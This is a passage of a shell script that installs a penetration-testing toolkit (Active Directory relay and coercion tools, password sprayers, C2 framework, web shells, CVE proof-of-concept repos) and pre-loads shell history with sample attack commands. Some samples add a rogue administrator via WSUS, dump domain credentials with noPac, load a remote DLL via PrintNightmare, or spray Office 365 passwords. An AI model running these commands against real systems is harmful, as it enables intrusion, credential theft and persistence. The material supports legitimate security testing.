echo "alias impacket-addspn='python3 $INTERNALS_DIR/krbrelayx/addspn.py'" >> ~/.zshrc
echo "alias impacket-dnstool='python3 $INTERNALS_DIR/krbrelayx/dnstool.py'" >> ~/.zshrc
echo "alias impacket-krbrelayx='python3 $INTERNALS_DIR/krbrelayx/krbrelayx.py'" >> ~/.zshrc
echo "alias impacket-printerbug='python3 $INTERNALS_DIR/krbrelayx/printerbug.py'" >> ~/.zshrc

# Ldapnomnom
cd $INTERNALS_DIR
wget https://github.com/lkarlslund/ldapnomnom/releases/download/v1.5.1/ldapnomnom-linux-x64
wget https://github.com/lkarlslund/ldapnomnom/releases/download/v1.5.1/ldapnomnom-linux-x64-obfuscated
wget https://github.com/lkarlslund/ldapnomnom/releases/download/v1.5.1/ldapnomnom-windows-x64.exe
wget https://github.com/lkarlslund/ldapnomnom/releases/download/v1.5.1/ldapnomnom-windows-x64-obfuscated.exe
chmod +x ldapnomnom-linux-x64
chmod +x ldapnomnom-linux-x64-obfuscated
echo "alias ldapnomnom='$INTERNALS_DIR/ldapnomnom-linux-x64'" >> ~/.zshrc
echo "alias ldapnomnom_obfuscated='$INTERNALS_DIR/ldapnomnom-linux-x64-obfuscated'" >> ~/.zshrc

# LdapRelayScan
cd $INTERNALS_DIR
git clone https://github.com/zyn3rgy/LdapRelayScan.git
cd LdapRelayScan
python3 -m venv .
source bin/activate
python3 -m pip install -r requirements_exact.txt
deactivate
echo "alias LdapRelayScan='$INTERNALS_DIR/LdapRelayScan/bin/python3 $INTERNALS_DIR/LdapRelayScan/LdapRelayScan.py'" >> ~/.zshrc
echo "LdapRelayScan -method LDAPS -dc-ip \$DC" >> ~/.zsh_history

# Ldapsearch-ad
pipx install git+https://github.com/yaap7/ldapsearch-ad || echo "[-] Failed to install Ldapsearch-ad"
echo "ldapsearch-ad.py -l 10.0.0.1 -t info" >> ~/.zsh_history

# Ldeep
cd $INTERNALS_DIR
pipx install ldeep
echo "ldeep ldap -u \$USER -p \$PASS -d \$DOMAIN -s ldap://\$DC all" >> ~/.zsh_history

# Ligolo-ng
cd $INTERNALS_DIR
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.8.2/ligolo-ng_agent_0.8.2_linux_amd64.tar.gz
tar -xzf ligolo-ng_agent_0.8.2_linux_amd64.tar.gz agent
mv agent ligolo-ng-agent-linux
rm ligolo-ng_agent_0.8.2_linux_amd64.tar.gz
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.8.2/ligolo-ng_agent_0.8.2_windows_amd64.zip
unzip ligolo-ng_agent_0.8.2_windows_amd64.zip agent.exe
mv agent.exe ligolo-ng-agent-windows
rm ligolo-ng_agent_0.8.2_windows_amd64.zip
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.8.2/ligolo-ng_proxy_0.8.2_linux_amd64.tar.gz
tar -xzf ligolo-ng_proxy_0.8.2_linux_amd64.tar.gz proxy
mv proxy ligolo-ng-proxy-linux
rm ligolo-ng_proxy_0.8.2_linux_amd64.tar.gz
wget https://github.com/nicocha30/ligolo-ng/releases/download/v0.8.2/ligolo-ng_proxy_0.8.2_windows_amd64.zip
unzip ligolo-ng_proxy_0.8.2_windows_amd64.zip proxy.exe
mv proxy.exe ligolo-ng-proxy-windows
rm ligolo-ng_proxy_0.8.2_windows_amd64.zip

# Magisk
cd $MOBILE_DIR
mkdir Magisk
cd Magisk
wget https://github.com/topjohnwu/Magisk/releases/download/v30.4/app-debug.apk -O Magisk_app_debug.apk
wget https://github.com/topjohnwu/Magisk/releases/download/v30.4/Magisk-v30.4.apk -O Magisk-v30.4.apk

# MailSniper
cd $RECON_DIR
git clone https://github.com/dafthack/MailSniper.git

# Malimite
cd $MOBILE_DIR
wget https://github.com/LaurieWired/Malimite/releases/download/1.2/Malimite-1-2.zip -O Malimite.zip
unzip -q Malimite.zip -d Malimite
rm Malimite.zip
echo "alias malimite='java -jar $MOBILE_DIR/Malimite/Malimite-1-2.jar'" >> ~/.zshrc

# Manspider
cd $INTERNALS_DIR
pipx install git+https://github.com/blacklanternsecurity/MANSPIDER || echo "[-] Failed to install Manspider"
echo "manspider 10.10.10.0/24 -e xml -c DefaultPassword cpassword -n -u \$USER -p \$PASS -d \$DOMAIN" >> ~/.zsh_history
echo "manspider 10.10.10.0/24 -e ps1 -c SecureString pwd \$Pass -n -u \$USER -p \$PASS -d \$DOMAIN" >> ~/.zsh_history
echo "manspider 10.10.10.0/24 -e kdb kdbx -n -u \$USER -p \$PASS -d \$DOMAIN" >> ~/.zsh_history

# Many-passwords (default credentials)
cd $PASSCRACK_DIR
git clone https://github.com/many-passwords/many-passwords.git

# Mdk4
cd $WIFI_DIR
wget https://github.com/aircrack-ng/mdk4/releases/download/4.2/mdk4.zip
unzip mdk4.zip
rm mdk4.zip
echo "alias mdk4='$WIFI_DIR/mdk4'" >> ~/.zshrc
echo "mdk4 wlan0 p -t <hiddenBSSID> -f wordlist.txt" >> ~/.zsh_history

# Mentalist
cd $PASSCRACK_DIR
wget https://github.com/sc0tfree/mentalist/releases/download/v1.0/Mentalist-v1.0-Linux-x86_64.zip
unzip -q Mentalist-v1.0-Linux-x86_64.zip Mentalist
chmod +x Mentalist
rm Mentalist-v1.0-Linux-x86_64.zip
echo "alias mentalist='$PASSCRACK_DIR/Mentalist'" >> ~/.zshrc

# Mentalist_chains
cd $PASSCRACK_DIR
git clone https://github.com/afkfr0mkeyb0ard/Mentalist_chains.git

# MFASweep
cd $RECON_DIR
wget https://raw.githubusercontent.com/dafthack/MFASweep/refs/heads/master/MFASweep.ps1

# Mhydeath
cd $INTERNALS_DIR
git clone https://github.com/zer0condition/mhydeath.git

# Mitm6
pipx install git+https://github.com/dirkjanm/mitm6 || echo "[-] Failed to install Mitm6"
echo "mitm6 -i eth0 -d domain.local -hb [donotrespondtoFILE] [-hw <target>] [--ignore-nofqnd]" >> ~/.zsh_history

# Monolith
cd $RECON_DIR
wget https://github.com/Y2Z/monolith/releases/download/v2.10.0/monolith-gnu-linux-x86_64
mv monolith-gnu-linux-x86_64 monolith
chmod +x monolith
echo "alias monolith='$RECON_DIR/monolith'" >> ~/.zshrc
echo "monolith https://www.google.com -o %title%.%timestamp%.html" >> ~/.zsh_history

# MS17-010
cd $INTERNALS_DIR
git clone https://github.com/worawit/MS17-010.git

# Msldap
cd $INTERNALS_DIR
pipx install git+https://github.com/skelsec/msldap.git

# MSOLSpray
cd $RECON_DIR
git clone https://github.com/MartinIngesen/MSOLSpray.git
echo "alias MSOLSpray='python3 $RECON_DIR/MSOLSpray/MSOLSpray.py'" >> ~/.zshrc
echo "MSOLSpray --userlist users.txt --password pass123" >> ~/.zsh_history

# Mssqlrelay
cd $INTERNALS_DIR
pipx install git+https://github.com/CompassSecurity/mssqlrelay.git
echo "mssqlrelay checkall -scheme ldap -target \$IP -ns \$DC -u \$USER@\$DOMAIN -p \$PASS -windows-auth" >> ~/.zsh_history

# Neo-reGeorg
cd $INTERNALS_DIR
git clone https://github.com/L-codes/Neo-reGeorg.git
echo "alias Neo-reGeorg='python3 $INTERNALS_DIR/Neo-reGeorg/neoreg.py'" >> ~/.zshrc

# Netcredz
cd $INTERNALS_DIR
git clone https://github.com/joey-melo/netcredz.git
echo "alias netcredz='python3 $INTERNALS_DIR/netcredz/netcredz.py'" >> ~/.zshrc
echo "netcredz -f capture.pcap" >> ~/.zsh_history

# Netexec
cd $INTERNALS_DIR
pipx install git+https://github.com/Pennyw0rth/NetExec || echo "[-] Failed to install Netexec"
echo "netexec smb 192.168.0.0/24" >> ~/.zsh_history
echo "netexec smb \$IP -u \$USER -p \$PASS -d \$DOMAIN" >> ~/.zsh_history

# Nmap
cd $INTERNALS_DIR
sudo apt-get -y install nmap
echo "nmap -p- -Pn -sV -oA nmap_result \$IP" >> ~/.zsh_history

# Nomore403
cd $WEB_DIR
git clone https://github.com/devploit/nomore403.git
cd nomore403
wget https://github.com/devploit/nomore403/releases/download/v1.1.8/nomore403_linux_amd64 -O nomore403
chmod +x nomore403
echo "alias nomore403='$WEB_DIR/nomore403/nomore403'" >> ~/.zshrc
echo "nomore403 -u 'https://example.com/admin'" >> ~/.zsh_history

# NoPac
cd $INTERNALS_DIR
git clone https://github.com/Ridter/noPac.git
cd noPac
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias noPac='$INTERNALS_DIR/noPac/bin/python3 $INTERNALS_DIR/noPac/noPac.py'" >> ~/.zshrc
echo "python noPac.py \$DOMAIN/\$USER:\$PASS' -dc-ip \$DC -dc-host \$DC_HOST --impersonate administrator -dump" >> ~/.zsh_history

# NTLMRecon
cd $RECON_DIR
pipx install git+https://github.com/pwnfoo/NTLMRecon.git
echo "ntlmrecon --input 192.168.1.1/24 --outfile ntlmrecon-ranges.csv" >> ~/.zsh_history

# NTLMreflection
cd $INTERNALS_DIR
git clone https://github.com/mverschu/CVE-2025-33073.git
echo "alias ntlmreflection='python3 $INTERNALS_DIR/CVE-2025-33073/CVE-2025-33073.py'" >> ~/.zshrc
echo "ntlmreflection -u \$DOMAIN\\\$USER -p \$PASS --attacker-ip 192.168.178.49 --dns-ip 192.168.0.1 --dc-fqdn DC01.domain.local --target 192.168.178.65 --target-ip 192.168.178.65 --cli-only --socks" >> ~/.zsh_history

# Ntlmscan
cd $RECON_DIR
git clone https://github.com/nyxgeek/ntlmscan.git
echo "alias ntlmscan='python3 $RECON_DIR/ntlmscan/ntlmscan.py'" >> ~/.zshrc
echo "ntlmscan --host autodiscover.domain.com" >> ~/.zsh_history

# Ntlm_theft
cd $INTERNALS_DIR
git clone https://github.com/Greenwolf/ntlm_theft.git
pipx install xlsxwriter
echo "alias ntlm_theft='python3 $INTERNALS_DIR/ntlm_theft/ntlm_theft.py'" >> ~/.zshrc
echo "ntlm_theft -g all -s \$KALI-IP -f test" >> ~/.zsh_history

# NTLMv1-multi
cd $INTERNALS_DIR
git clone https://github.com/evilmog/ntlmv1-multi.git

# Nuclei
cd $WEB_DIR
wget https://github.com/projectdiscovery/nuclei/releases/download/v3.11.1/nuclei_3.11.1_linux_amd64.zip
unzip nuclei_3.11.1_linux_amd64.zip nuclei
echo "alias nuclei='$WEB_DIR/nuclei'" >> ~/.zshrc
echo "nuclei -u https://exemple.com -t template.yaml" >> ~/.zsh_history

# O365enum
cd $RECON_DIR
git clone https://github.com/gremwell/o365enum.git
echo "alias o365enum='python3 $RECON_DIR/o365enum/o365enum.py'" >> ~/.zshrc
echo "o365enum -u users.txt -p Password2 -n 1 -m {activesync,autodiscover,office.com}" >> ~/.zsh_history

# O365recon
cd $RECON_DIR
git clone https://github.com/nyxgeek/o365recon.git

# O365spray
cd $RECON_DIR
pipx install git+https://github.com/0xZDH/o365spray.git
echo "o365spray --validate --domain test.com" >> ~/.zsh_history
echo "o365spray --enum -U usernames.txt --domain test.com" >> ~/.zsh_history
echo "o365spray --spray -U usernames.txt -P passwords.txt --count 2 --lockout 5 --domain test.com" >> ~/.zsh_history

# Objection
cd $MOBILE_DIR
pipx install objection
echo "objection --help" >> ~/.zsh_history

# OpenRedireX
cd $WEB_DIR
git clone https://github.com/devanshbatham/OpenRedireX.git
cd OpenRedireX
chmod +x setup.sh
./setup.sh

# PassTheCert
cd $INTERNALS_DIR
git clone https://github.com/AlmondOffSec/PassTheCert.git
echo "alias impacket-passthecert='python3 $INTERNALS_DIR/PassTheCert/Python/passthecert.py'" >> ~/.zshrc
echo "impacket-passthecert -action add_computer -crt user.crt -key user.key -domain \$DOMAIN -dc-ip \$DC" >> ~/.zsh_history
echo "impacket-passthecert -action modify_user -crt user.crt -key user.key -domain \$DOMAIN -dc-ip \$DC -target user_sam -new-pass" >> ~/.zsh_history
echo "impacket-passthecert -action modify_user -crt user.crt -key user.key -domain \$DOMAIN -dc-ip \$DC -target user_sam -elevate" >> ~/.zsh_history

# PayloadsAllTheThings
cd $WEB_DIR
git clone https://github.com/swisskyrepo/PayloadsAllTheThings.git

# PayloadEverything
cd $WEB_DIR
git clone https://github.com/afkfr0mkeyb0ard/PayloadEverything.git

# PCredz
cd $INTERNALS_DIR
git clone https://github.com/lgandx/PCredz.git
cd PCredz
python3 -m venv .
source bin/activate
sudo apt-get -y install python3-pip libpcap-dev file && pip3 install Cython && pip3 install python-libpcap || echo "[-] Failed to install PCredz"
deactivate
echo "alias PCredz='$INTERNALS_DIR/PCredz/bin/python3 $INTERNALS_DIR/PCredz/Pcredz'" >> ~/.zshrc
echo "PCredz -f capture.pcap" >> ~/.zsh_history

# PEASS-ng
cd $INTERNALS_DIR
mkdir PEASS-ng
cd PEASS-ng
wget https://github.com/peass-ng/PEASS-ng/releases/download/20251007-02ee8e3f/winPEAS.bat
wget https://github.com/peass-ng/PEASS-ng/releases/download/20251007-02ee8e3f/winPEASx64.exe
wget https://github.com/peass-ng/PEASS-ng/releases/download/20251007-02ee8e3f/linpeas.sh
wget https://github.com/peass-ng/PEASS-ng/releases/download/20251007-02ee8e3f/linpeas_darwin_amd64
wget https://github.com/peass-ng/PEASS-ng/releases/download/20251007-02ee8e3f/linpeas_linux_amd64
wget https://raw.githubusercontent.com/61106960/adPEAS/refs/heads/main/adPEAS.ps1
wget https://raw.githubusercontent.com/61106960/adPEAS/refs/heads/main/adPEAS-Light.ps1

# PetitPotam
cd $INTERNALS_DIR
git clone https://github.com/topotam/PetitPotam.git
git clone https://github.com/ly4k/PetitPotam.git PetitPotam-ly4k
echo "alias PetitPotam='python3 $INTERNALS_DIR/PetitPotam/PetitPotam.py'" >> ~/.zshrc
echo "python3 PetitPotam.py \$KALI-IP \$DC" >> ~/.zsh_history
echo "PetitPotam \$KALI-IP \$DC" >> ~/.zsh_history

# Phishing-HTML-linter
cd $REDTEAM
git clone https://github.com/pentest01/phishing-HTML-linter.git

# PKINITtools
cd $INTERNALS_DIR
git clone https://github.com/dirkjanm/PKINITtools.git
cd PKINITtools
python3 -m venv .
source bin/activate
pip3 install impacket minikerberos
deactivate
echo "alias impacket-getnthash='$INTERNALS_DIR/PKINITtools/bin/python3 $INTERNALS_DIR/PKINITtools/getnthash.py'" >> ~/.zshrc
echo "alias impacket-gets4uticket='$INTERNALS_DIR/PKINITtools/bin/python3 $INTERNALS_DIR/PKINITtools/gets4uticket.py'" >> ~/.zshrc
echo "alias impacket-gettgtpkinit='$INTERNALS_DIR/PKINITtools/bin/python3 $INTERNALS_DIR/PKINITtools/gettgtpkinit.py'" >> ~/.zshrc
echo "impacket-getnthash" >> ~/.zsh_history
echo "impacket-gets4uticket" >> ~/.zsh_history
echo "impacket-gettgtpkinit" >> ~/.zsh_history

# Pre2k
cd $INTERNALS_DIR
git clone https://github.com/garrettfoster13/pre2k.git
cd pre2k
python3 -m venv .
source bin/activate
pip3 install .
deactivate
echo "alias pre2k='$INTERNALS_DIR/pre2k/bin/python3 $INTERNALS_DIR/pre2k/bin/pre2k'" >> ~/.zshrc
echo "pre2k auth -u \$USER -p \$PASS -d \$DOMAIN -dc-ip \$DC -verbose" >> ~/.zsh_history

# PrintNightmare
cd $INTERNALS_DIR
git clone https://github.com/cube0x0/CVE-2021-1675.git PrintNightmare
git clone https://github.com/ly4k/PrintNightmare.git PrintNightmare-ly4k
echo "python3 CVE-2021-1675.py domain.local/user:pass@ip '\\your_ip\smb\your_dll.dll'" >> ~/.zsh_history

# PrivescCheck
cd $INTERNALS_DIR
wget https://github.com/itm4n/PrivescCheck/releases/download/2025.10.06-1/PrivescCheck.ps1

# Probable-Wordlists
cd $PASSCRACK_DIR
git clone https://github.com/berzerk0/Probable-Wordlists.git

# Pypycatz
pipx install git+https://github.com/skelsec/pypykatz || echo "[-] Failed to install Pypycatz"
echo "pypykatz lsa minidump lsass.dmp" >> ~/.zsh_history

# PyScan
cd $INTERNALS_DIR
git clone https://github.com/afkfr0mkeyb0ard/PyScan.git
echo "alias pyscan='python3 $INTERNALS_DIR/PyScan/pyscan.py'" >> ~/.zshrc
echo "pyscan" >> ~/.zsh_history

# Pywhisker
cd $INTERNALS_DIR
pipx install git+https://github.com/ShutdownRepo/pywhisker.git
echo "pywhisker -d \$DOMAIN -u \$USER -p \$PASS --target 'user2' --action 'list'" >> ~/.zsh_history

# Pywsus
cd $INTERNALS_DIR
git clone https://github.com/GoSecure/pywsus
cd pywsus
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
wget https://download.sysinternals.com/files/PSTools.zip
unzip PSTools.zip PsExec64.exe
echo "alias pywsus='$INTERNALS_DIR/pywsus/bin/python3 $INTERNALS_DIR/pywsus/pywsus.py'" >> ~/.zshrc
echo "python3 pywsus.py --host <your-ip> --port 8530 --executable $INTERNALS_DIR/pywsus/PsExec64.exe --command '/accepteula /s cmd.exe /c \"net user adm1n Password?1011 /add && net localgroup Administrators adm1n /add\"'" >> ~/.zsh_history

# Rcat
cd $GENERAL_DIR
wget https://github.com/0xfalafel/rcat/releases/download/0.4/rcat_amd64 -O rcat
chmod +x rcat
echo "alias rcat='$GENERAL_DIR/rcat'" >> ~/.zshrc
echo "rcat -l 4445 --pwn" >> ~/.zsh_history

# Responder
cd $INTERNALS_DIR
git clone https://github.com/lgandx/Responder.git
cd Responder
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias responder='$INTERNALS_DIR/Responder/bin/python3 $INTERNALS_DIR/Responder/Responder.py'" >> ~/.zshrc
echo "responder -I eth0" >> ~/.zsh_history

# Ridenum
cd $INTERNALS_DIR
git clone https://github.com/trustedsec/ridenum.git
echo "alias ridenum='$INTERNALS_DIR/ridenum/ridenum.py'" >> ~/.zshrc
echo "ridenum \$IP 500 50000" >> ~/.zsh_history

# RootAVD
cd $MOBILE_DIR
git clone https://gitlab.com/newbit/rootAVD
echo "alias rootAVD='$MOBILE_DIR/rootAVD/rootAVD.sh'" >> ~/.zshrc
echo "rootAVD ListAllAVDs" >> ~/.zsh_history

# RottenPotatoNG
cd $INTERNALS_DIR
git clone https://github.com/breenmachine/RottenPotatoNG.git

# RSMangler
cd $PASSCRACK_DIR
git clone https://github.com/digininja/RSMangler.git
echo "alias rsmangler='$PASSCRACK_DIR/RSMangler/rsmangler.rb'" >> ~/.zshrc

# Rtl8812au
cd $WIFI_DIR
#sudo apt-get update
#sudo apt-get -y install dkms bc mokutil linux-headers-generic build-essential libelf-dev
#reboot
#git clone -b v5.6.4.2 https://github.com/aircrack-ng/rtl8812au.git
#cd rtl8812au
#sudo make dkms_install
#reboot

# Rusthound
cd $INTERNALS_DIR
cargo install rusthound-ce
echo "alias rusthound-ce='$HOME/.cargo/bin/rusthound-ce'" >> ~/.zshrc
echo "rusthound-ce -d \$DOMAIN -u \$USER@\$DOMAIN -z" >> ~/.zsh_history

# Rustscan
cd $INTERNALS_DIR
wget https://github.com/bee-san/RustScan/releases/download/2.4.1/x86_64-linux-rustscan.tar.gz.zip
unzip x86_64-linux-rustscan.tar.gz.zip
tar -xvf x86_64-linux-rustscan.tar.gz
rm x86_64-linux-rustscan.tar.gz
rm x86_64-linux-rustscan.tar.gz.zip
echo "alias rustscan='$INTERNALS_DIR/rustscan'" >> ~/.zshrc
echo "rustscan -a 192.168.0.0/24" >> ~/.zsh_history

# SCCMHunter
cd $INTERNALS_DIR
pipx install git+https://github.com/garrettfoster13/sccmhunter/
echo "alias sccmhunter='sccmhunter.py'" >> ~/.zshrc

# SecLists
cd $WEB_DIR
git clone https://github.com/danielmiessler/SecLists.git
cd SecLists
cd Passwords
wget https://github.com/brannondorsey/naive-hashcat/releases/download/data/rockyou.txt

# ShareHound
cd $INTERNALS_DIR
pipx install git+ https://github.com/p0dalirius/ShareHound.git

# SharpHound
cd $INTERNALS_DIR
wget https://github.com/SpecterOps/SharpHound/releases/download/v2.7.2/SharpHound_v2.7.2_windows_x86.zip -O SharpHound.zip
unzip -q SharpHound.zip -d SharpHound
rm SharpHound.zip

# Shortscan
cd $WEB_DIR
go install github.com/bitquark/shortscan/cmd/shortscan@latest
echo "alias shortscan='~/go/bin/shortscan'" >> ~/.zshrc
echo "shortscan http://example.org/" >> ~/.zsh_history

# Simplify
cd $MOBILE_DIR
mkdir Simplify
cd Simplify
wget https://github.com/CalebFenton/simplify/releases/download/v1.3.0/simplify-1.3.0.jar
echo "alias simplify='java -jar $MOBILE_DIR/Simplify/simplify-1.3.0.jar'" >> ~/.zshrc
echo "simplify -v" >> ~/.zsh_history

# Sliver
cd $REDTEAM
wget https://github.com/BishopFox/sliver/releases/download/v1.5.43/sliver-client_linux
wget https://github.com/BishopFox/sliver/releases/download/v1.5.43/sliver-server_linux
chmod +x sliver-client_linux
chmod +x sliver-server_linux
echo "alias sliver-server='$REDTEAM/sliver-server_linux'" >> ~/.zshrc
echo "alias sliver-client='$REDTEAM/sliver-client_linux'" >> ~/.zshrc

# Smbclientng
cd $INTERNALS_DIR
pipx install smbclientng

# Smbmap
#cd $INTERNALS_DIR
#pipx install git+https://github.com/ShawnDEvans/smbmap.git
echo "smbmap -u \$USER -p \$PASS -d \$DOMAIN -H \$IP" >> ~/.zsh_history

# Smuggler
cd $WEB_DIR
git clone https://github.com/defparam/smuggler.git
echo "alias smuggler='python3 $WEB_DIR/smuggler/smuggler.py'" >> ~/.zshrc

# Smugglo
cd $REDTEAM
git clone https://github.com/b3rito/smugglo.git

# Snoop
cd $RECON_DIR
mkdir Snoop
cd Snoop
wget https://github.com/snooppr/snoop/releases/download/v1.4.2__2025-1-1/Snoop_for_GNU_Linux.rar
unrar x Snoop_for_GNU_Linux.rar
rm Snoop_for_GNU_Linux.rar

# Sourcemapper
cd $WEB_DIR
go install github.com/denandz/sourcemapper@latest
echo "alias sourcemapper='~/go/bin/sourcemapper'" >> ~/.zshrc
echo "sourcemapper -url 'https://DOMAIN/file.js.map' -output ~/Desktop -insecure --header 'User-Agent: Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/135.0.0.0 Safari/537.36'" >> ~/.zsh_history

# Spiderfoot
# Installed by default on Kali but remove comments to install
# cd $RECON_DIR
# git clone https://github.com/smicallef/spiderfoot.git
# cd spiderfoot
# python3 -m venv .
# source bin/activate
# pip3 install -r requirements.txt
# deactivate
# echo "alias spiderfoot='$RECON_DIR/spiderfoot/bin/python3 $RECON_DIR/spiderfoot/sf.py'" >> ~/.zshrc
echo "spiderfoot -l 127.0.0.1:5001" >> ~/.zsh_history
 
# Spoofcheck
cd $RECON_DIR
git clone https://github.com/a6avind/spoofcheck.git
cd spoofcheck
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias spoofcheck='$RECON_DIR/spoofcheck/bin/python3 $RECON_DIR/spoofcheck/spoofcheck.py'" >> ~/.zshrc
echo "spoofcheck <domain>" >> ~/.zsh_history

# SQLmap
cd $WEB_DIR
git clone --depth 1 https://github.com/sqlmapproject/sqlmap.git
echo "alias sqlmap='python3 $WEB_DIR/sqlmap/sqlmap.py'" >> ~/.zshrc

# Swaks
cd $RECON_DIR
wget https://github.com/jetmore/swaks/releases/download/v20240103.0/swaks-20240103.0.tar.gz
tar -xzf swaks-20240103.0.tar.gz
rm swaks-20240103.0.tar.gz
echo "alias swaks='$RECON_DIR/swaks-20240103.0/swaks'" >> ~/.zshrc

# TargetedKerberoast
cd $INTERNALS_DIR
git clone https://github.com/ShutdownRepo/targetedKerberoast.git
cd targetedKerberoast
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias impacket-targetedKerberoast='$INTERNALS_DIR/targetedKerberoast/bin/python3 $INTERNALS_DIR/targetedKerberoast/targetedKerberoast.py'" >> ~/.zshrc
echo "impacket-targetedKerberoast -v -d \$DOMAIN -u \$USER -p \$PASS" >> ~/.zsh_history

# TeamsEnum
cd $RECON_DIR
git clone https://github.com/sse-secure-systems/TeamsEnum.git
cd TeamsEnum
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias teamsenum='$RECON_DIR/TeamsEnum/bin/python3 $RECON_DIR/TeamsEnum/TeamsEnum.py'" >> ~/.zshrc
echo "teamsenum -a password -u <username> -f emails.txt" >> ~/.zsh_history

# Testssl
cd $WEB_DIR
git clone --depth 1 https://github.com/testssl/testssl.sh.git testssl
echo "alias testssl='$WEB_DIR/testssl/testssl.sh'" >> ~/.zshrc
echo "testssl https://example.com" >> ~/.zsh_history

# TheHarvester
cd $RECON_DIR
pipx install git+https://github.com/laramies/theHarvester.git

# Timeroast
cd $INTERNALS_DIR
git clone https://github.com/SecuraBV/Timeroast.git
echo "python3 timeroast.py" >> ~/.zsh_history

# TomcatSampleWebshell
cd $WEB_DIR
git clone https://github.com/afkfr0mkeyb0ard/TomcatSampleWebshell.git

# TREVORspray
cd $RECON_DIR
pipx install git+https://github.com/blacklanternsecurity/TREVORspray.git
echo "trevorspray --recon evilcorp.com" >> ~/.zsh_history
echo "trevorspray --recon evilcorp.com -u emails.txt --threads 3" >> ~/.zsh_history

# Trufflehog
cd $RECON_DIR
wget https://github.com/trufflesecurity/trufflehog/releases/download/v3.90.8/trufflehog_3.90.8_linux_amd64.tar.gz
tar -xzf trufflehog_3.90.8_linux_amd64.tar.gz
rm README.md LICENSE trufflehog_3.90.8_linux_amd64.tar.gz
chmod +x trufflehog
echo "alias trufflehog='$RECON_DIR/trufflehog'" >> ~/.zshrc
echo "trufflehog git https://github.com/trufflesecurity/test_keys --results=verified,unknown" >> ~/.zsh_history
echo "trufflehog github --org=trufflesecurity --results=verified,unknown" >> ~/.zsh_history
echo "trufflehog s3 --bucket=<bucket name> --results=verified,unknown" >> ~/.zsh_history

# Vita
cd $RECON_DIR
wget https://github.com/junnlikestea/vita/releases/download/0.1.16/vita-0.1.16-x86_64-unknown-linux-musl.tar.gz
tar -xzf vita-0.1.16-x86_64-unknown-linux-musl.tar.gz
rm vita-0.1.16-x86_64-unknown-linux-musl.tar.gz
mv vita-0.1.16-x86_64-unknown-linux-musl/vita .
rm -r vita-0.1.16-x86_64-unknown-linux-musl
echo "alias vita='$RECON_DIR/vita'" >> ~/.zshrc
echo "vita -d hackerone.com" >> ~/.zsh_history

# Waybackurls
cd $WEB_DIR
wget https://github.com/tomnomnom/waybackurls/releases/download/v0.1.0/waybackurls-linux-amd64-0.1.0.tgz
tar -xzf waybackurls-linux-amd64-0.1.0.tgz
rm waybackurls-linux-amd64-0.1.0.tgz
chmod +x waybackurls
echo "alias waybackurls='$WEB_DIR/waybackurls'" >> ~/.zshrc 

# Waybackurls-py
cd $WEB_DIR
git clone https://github.com/BDadmehr0/waybackurls-py.git

# WebCacheVulnerabilityScanner
cd $WEB_DIR
wget https://github.com/Hackmanit/Web-Cache-Vulnerability-Scanner/releases/download/1.4.2/web-cache-vulnerability-scanner_1.4.2_linux_amd64.tar.gz
tar -xzf web-cache-vulnerability-scanner_1.4.2_linux_amd64.tar.gz
rm web-cache-vulnerability-scanner_1.4.2_linux_amd64.tar.gz
echo "alias web-cache-vulnerability-scanner='$WEB_DIR/wcvs'" >> ~/.zshrc

# Webclientservicescanner
cd $INTERNALS_DIR
pipx install git+https://github.com/Hackndo/WebclientServiceScanner || echo "[-] Failed to install Webclientservicescanner"
pipx ensurepath
echo "webclientservicescanner \$DOMAIN/\$USER:\$PASS@10.10.10.0/24" >> ~/.zsh_history

# Weevely3
cd $WEB_DIR
git clone https://github.com/epinna/weevely3.git
echo "alias weevely3='python3 $WEB_DIR/weevely3/weevely.py'" >> ~/.zshrc
echo "weevely3 generate <password> <path>" >> ~/.zsh_history
echo "weevely3 <URL> <password> <cmd>" >> ~/.zsh_history

# Wef
cd $WIFI_DIR
git clone https://github.com/D3Ext/WEF.git
echo "alias wef='sudo bash $WIFI_DIR/WEF/wef'" >> ~/.zshrc

# Wi-Fi Hotspot
cd $WIFI_DIR
wget https://github.com/lakinduakash/linux-wifi-hotspot/releases/download/v4.7.2/linux-wifi-hotspot_4.7.2_amd64.deb
chmod +x linux-wifi-hotspot_4.7.2_amd64.deb
sudo apt -y install ./linux-wifi-hotspot_4.7.2_amd64.deb

# Windows-Exploit-Suggester
cd $INTERNALS_DIR
git clone https://github.com/AonCyberLabs/Windows-Exploit-Suggester.git
echo "alias windows-exploit-suggester='python2.7 $INTERNALS_DIR/Windows-Exploit-Suggester/windows-exploit-suggester.py'" >> ~/.zshrc
echo "windows-exploit-suggester --update" >> ~/.zsh_history
echo "windows-exploit-suggester --database 2014-06-06-mssb.xlsx --systeminfo win7sp1-systeminfo.txt" >> ~/.zsh_history

# Wpscan
# Installed by default on Kali
echo "wpscan --url 'https://example.com/' --user-agent 'Windows Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:137.0) Gecko/20100101 Firefox/137.0' -e vp,vt,cb,dbe,u1-50 --api-token <yourapitoken>" >> ~/.zsh_history

# Ysoserial
cd $WEB_DIR
wget https://github.com/frohoff/ysoserial/releases/download/v0.0.6/ysoserial-all.jar

echo "[+] All tools were setup."

#############################################################
### Installation of the scripts/exploits
#############################################################

echo "[+] Downloading scripts/exploits"

# Cpassword_decrypt
cd $INTERNALS_DIR
pipx install git+https://github.com/t0thkr1s/gpp-decrypt.git --include-deps

# CVE-2025-24071 (NTLM auth via ZIP/RAR)
cd $GENERAL_DIR
git clone https://github.com/0x6rss/CVE-2025-24071_PoC.git

# iLO4_add_admin
cd $INTERNALS_DIR
wget https://www.exploit-db.com/download/44005
mv 44005 iLO4_add_admin.py

# Proxyshell
cd $INTERNALS_DIR
git clone https://github.com/dmaasland/proxyshell-poc.git
cd proxyshell-poc
python3 -m venv .
source bin/activate
pip3 install -r requirements.txt
deactivate
echo "alias proxyshell-enumerate='$INTERNALS_DIR/proxyshell-poc/bin/python3 $INTERNALS_DIR/proxyshell-poc/proxyshell-enumerate.py'" >> ~/.zshrc
